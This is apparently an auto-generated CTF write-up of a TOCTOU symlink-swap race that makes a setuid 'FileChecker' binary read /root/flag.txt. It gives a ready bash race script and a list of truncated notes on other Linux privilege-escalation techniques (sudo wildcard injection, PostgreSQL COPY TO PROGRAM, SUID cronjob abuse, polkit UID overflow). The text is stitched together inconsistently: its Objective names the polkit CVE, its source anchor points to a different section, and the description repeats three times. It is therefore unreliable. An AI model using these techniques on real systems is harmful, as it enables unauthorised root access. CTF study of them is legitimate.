# Linux Privilege Escalation and Service Exploitation - TOCTOU Symlink Swap Race on FileChecker (STEM CTF 2019)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-77DCAEF0C50267A4`
> Repository: ljagiello/ctf-skills
> Original path: ctf-misc/linux-privesc.md
> Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-misc/linux-privesc.md#sudo-wildcard-parameter-injection-via-fnmatch-dump-htb
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** CTF Skills
**Difficulty:** 

## Description

A setuid binary checks a path's ownership/permissions with stat() and only then open()s it (or vice versa) — the classic Time-Of-Check / Time-Of-Use window. Run two tight loops in parallel: one rapidly alternates a symlink between a dummy file (that passes the check) and /root/flag.txt (that the attacker cannot read), the other invokes the checker and greps for the flag marker. Eventually the two line up and the checker reads the flag while it passed validation on the dummy.

## Concept

A setuid binary checks a path's ownership/permissions with stat() and only then open()s it (or vice versa) — the classic Time-Of-Check / Time-Of-Use window. Run two tight loops in parallel: one rapidly alternates a symlink between a dummy file (that passes the check) and /root/flag.txt (that the attacker cannot read), the other invokes the checker and greps for the flag marker. Eventually the two line up and the checker reads the flag while it passed validation on the dummy.

## Objective

Apply the documented CVE-2018-19788 — polkit UID Integer Overflow → Systemd RCE (OTW Advent 2018) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently reproduced or executed in a challenge environment.

## Indicators

- Sudo's fnmatch() matches * across argument boundaries including spaces, allowing injection of extra flags into a locked-down sudo command.
- Sudo Wildcard Parameter Injection via fnmatch (Dump HTB)
- Sudo's yacc parser has error recovery — it skips binary junk lines and keeps parsing for valid entries. Vixie cron, by contrast, rejects the entire file on the first syntax error.
- Crafted Pcap for /etc/sudoers.d (Dump HTB)
- Monit runs health-check scripts as root every 60 seconds. The script uses pgrep -lfa to find processes matching a regex, extracts their command line, modifies it (e.g., replaces ap
- Monit confcheck Process Command-Line Injection (Zero HTB)
- When multiple -d flags are specified, Apache uses the last one. Combined with -E (startup error log redirect), this provides both config control and output capture. Place Include /
- Apache -d Last-Wins ServerRoot Override (Zero HTB)
- Root cronjob copies files from a user-controlled directory (e.g., PostgreSQL data directory). Place a SUID (Set User ID) bash binary in the source directory — when the cronjob copi
- Backup Cronjob SUID Abuse (Slonik HTB)
- PostgreSQL superuser can execute OS commands via COPY TO PROGRAM. Read command output by writing to a temp file and using pg_read_file().
- PostgreSQL COPY TO PROGRAM RCE (Slonik HTB)
- pg_basebackup archives contain password hashes in pg_authid (file global/1260). SCRAM-SHA-256 hashes (format: SCRAM-SHA-256$4096:salt$stored_key:server_key) can be cracked offline.
- PostgreSQL Backup Credential Extraction (Slonik HTB)
- When a service only listens on a Unix socket (not TCP), use SSH local port forwarding to tunnel traffic to it. Works even when the user has /bin/false as login shell — the -T -fN f
- SSH Unix Socket Tunneling (Slonik HTB)
- Enumerate and mount NFS (Network File System) shares to find database backups, SSH keys, and config files with credentials: Key insight: NFS shares exported with (everyone) access
- NFS Share Exploitation for Sensitive Data (Slonik HTB)
- Root-owned systemd service (pc-print-deploy) runs binaries from a user-owned directory (/home/papercut/). The server-command shell script, owned by the papercut user, executes as r
- PaperCut Print Deploy Privilege Escalation (Bamboo HTB)
- Route traffic through a Squid proxy to reach internal services not directly accessible: Key insight: Squid proxies on port 3128 are a pivot point to internal services bound to 127.
- Squid Proxy Pivoting to Internal Services (Bamboo HTB)
- With MySQL access to the Zabbix database, reset the admin password directly: Key insight: With direct MySQL access to a Zabbix database, update the users table to set a known bcryp
- Zabbix Admin Password Reset via MySQL (Watcher HTB)
- Sudoers rule permits file with no argument restrictions. file -m tells it to read "magic" definitions from a user-specified directory, and it emits filenames from that directory in
- sudo file -m Magic File Directory Traversal (OTW Advent 2018)
- polkit treated UIDs greater than INT_MAX (2147483647) as "unknown user" and *skipped* authentication. Create a user with UID = 4020181224, then run systemctl enable --now /path/to/
- CVE-2018-19788 — polkit UID Integer Overflow → Systemd RCE (OTW Advent 2018)
- /etc/sudoers grants vim on a glob path — ctf ALL=(root) NOPASSWD: /usr/bin/vim /home/ctf/*/*/HackMe2.txt. The glob constrains the *pathname*, not the *file it refers to*. Create an
- Sudo Glob Path + Symlink Confused Deputy via vim (STEM CTF 2019)
- A setuid binary checks a path's ownership/permissions with stat() and only then open()s it (or vice versa) — the classic Time-Of-Check / Time-Of-Use window. Run two tight loops in
- TOCTOU Symlink Swap Race on FileChecker (STEM CTF 2019)

## Tools

file, tcpdump, python, docker, curl

## Phases

### analysis: Recognize TOCTOU Symlink Swap Race on FileChecker (STEM CTF 2019)

A setuid binary checks a path's ownership/permissions with stat() and only then open()s it (or vice versa) — the classic Time-Of-Check / Time-Of-Use window. Run two tight loops in parallel: one rapidly alternates a symlink between a dummy file (that passes the check) and /root/flag.txt (that the attacker cannot read), the other invokes the checker and greps for the flag marker. Eventually the two line up and the checker reads the flag while it passed validation on the dummy.

### exploitation: TOCTOU Symlink Swap Race on FileChecker (STEM CTF 2019)

Apply the documented toctou symlink swap race on filechecker (stem ctf 2019) technique with challenge-specific parameters and inspect the result.

```bash
# redirect.sh — swap the symlink forever
while true; do
    ln -sf dummy.txt link
    ln -sf /root/flag.txt link
done &

# runfile.sh — hammer the vulnerable binary; print when it leaks MCA{
while true; do
    ./FileChecker link 2>/dev/null | grep -m1 'MCA{' && break
done
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-misc/linux-privesc.md`
- Commit: `b616f89fcc3ffe8a40fbb086429a3db2a3df0b32`
- URL: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-misc/linux-privesc.md#sudo-wildcard-parameter-injection-via-fnmatch-dump-htb
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-misc/linux-privesc.md
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-misc/linux-privesc.md#crafted-pcap-for-etcsudoersd-dump-htb
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-misc/linux-privesc.md#monit-confcheck-process-command-line-injection-zero-htb
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-misc/linux-privesc.md#apache--d-last-wins-serverroot-override-zero-htb
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-misc/linux-privesc.md#backup-cronjob-suid-abuse-slonik-htb
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-misc/linux-privesc.md#postgresql-copy-to-program-rce-slonik-htb
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-misc/linux-privesc.md#postgresql-backup-credential-extraction-slonik-htb
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-misc/linux-privesc.md#ssh-unix-socket-tunneling-slonik-htb
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-misc/linux-privesc.md#nfs-share-exploitation-for-sensitive-data-slonik-htb
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-misc/linux-privesc.md#papercut-print-deploy-privilege-escalation-bamboo-htb
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-misc/linux-privesc.md#squid-proxy-pivoting-to-internal-services-bamboo-htb
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-misc/linux-privesc.md#zabbix-admin-password-reset-via-mysql-watcher-htb
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-misc/linux-privesc.md#sudo-file--m-magic-file-directory-traversal-otw-advent-2018
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-misc/linux-privesc.md#cve-2018-19788-polkit-uid-integer-overflow-systemd-rce-otw-advent-2018
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-misc/linux-privesc.md#sudo-glob-path-symlink-confused-deputy-via-vim-stem-ctf-2019
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-misc/linux-privesc.md#toctou-symlink-swap-race-on-filechecker-stem-ctf-2019

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
